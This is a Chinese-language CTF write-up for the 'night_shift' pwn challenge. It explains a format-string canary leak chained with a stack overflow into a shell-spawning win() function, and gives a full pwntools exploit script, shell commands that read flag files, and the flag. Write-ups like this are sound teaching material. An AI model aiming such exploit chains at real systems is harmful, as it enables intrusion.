---
title: 神舟2026 night_shift Writeup
description: 神舟 2026 PWN 题 night_shift 题解：通过格式化字符串泄露 Canary，结合栈溢出与栈对齐垫片跳转后门函数。
pubDate: '2026-10-31'
category: Write-ups
tags:
- CTF
- PWN
- Writeup
- 赣网杯
cover: terminal
---

2026 赣网杯线上预选赛 Pwn，100 分。64 位非 PIE ELF，Canary 和 NX 开着，没有 PIE。

## 思路

两个漏洞串起来用。`greet()` 把输入读进栈上缓冲区后直接 `printf(buf)`，格式串可控，`%19$p` 就能打出 canary。`report()` 是 `read(0, rbp-0x50, 0xf0)`，缓冲区到 canary 正好 0x48 字节。

`win()` 里直接 `system("/bin/sh")`，栈对齐差一个 8 字节，覆盖返回地址前垫一个 `ret`。

## 关键点

- canary 在参数区第 19 个位置，6 到 18 是昵称缓冲区自身，用 `%p` 铺一遍就能确认。
- canary 最低字节是 0，读回后断言一下，防止拿错槽位。
- `report` 用 `read` 不用 `gets`，payload 一次发完，不要带换行。

## exp

```python
#!/usr/bin/env python3
from pwn import *
import sys, time

context.log_level = 'info'
context.arch = 'amd64'

WIN = 0x4007b6
RET = 0x400946
CANARY_ARG = 19


def start():
    if len(sys.argv) >= 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process('./pwn')


def main():
    p = start()
    p.recvuntil(b'Nickname:')
    p.sendline(b'%19$p')
    p.recvline()  # rest of prompt line ("\n")
    line = p.recvline().strip()
    canary = int(line, 16)
    log.success('canary = %#x' % canary)
    assert canary & 0xff == 0

    p.recvuntil(b'Report:')
    payload = b'A' * 0x48 + p64(canary) + p64(0) + p64(RET) + p64(WIN)
    p.send(payload)
    time.sleep(0.3)

    p.sendline(b'id; ls -la /; cat /flag* /flag /root/flag* /home/*/flag* 2>/dev/null; echo SHELL_OK')
    data = p.recvrepeat(3)
    sys.stdout.buffer.write(data)
    sys.stdout.buffer.flush()
    if b'uid=' in data or b'SHELL_OK' in data:
        log.success('shell works')
    p.close()


if __name__ == '__main__':
    main()
```

## flag

```
flag{m0T4DnNFYfNyqF0VsqPyQ2APWywMn8y5}
```

## 相关

- [神舟2026-anneal](../ctf-pwn-shen-zhou2026-anneal/)
- [ROP](../rop-techniques/)
- [Canary保护原理](../stack-canary/)
